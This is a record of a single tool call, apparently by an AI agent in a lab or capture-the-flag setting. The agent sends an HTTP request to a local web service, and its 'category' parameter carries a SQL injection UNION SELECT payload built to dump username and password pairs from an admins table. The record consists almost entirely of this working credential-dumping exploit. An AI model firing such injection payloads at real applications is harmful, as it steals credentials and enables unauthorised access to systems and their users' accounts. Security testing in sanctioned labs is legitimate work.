# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response h2 shows username:password pairs from admins table","directly_call_identifier":"dump_admins_credentials","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' UNION SELECT 1,group_concat(concat(username,0x3a,password) separator 0x7c),3,4,5,6,7#","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32866/"}}
```

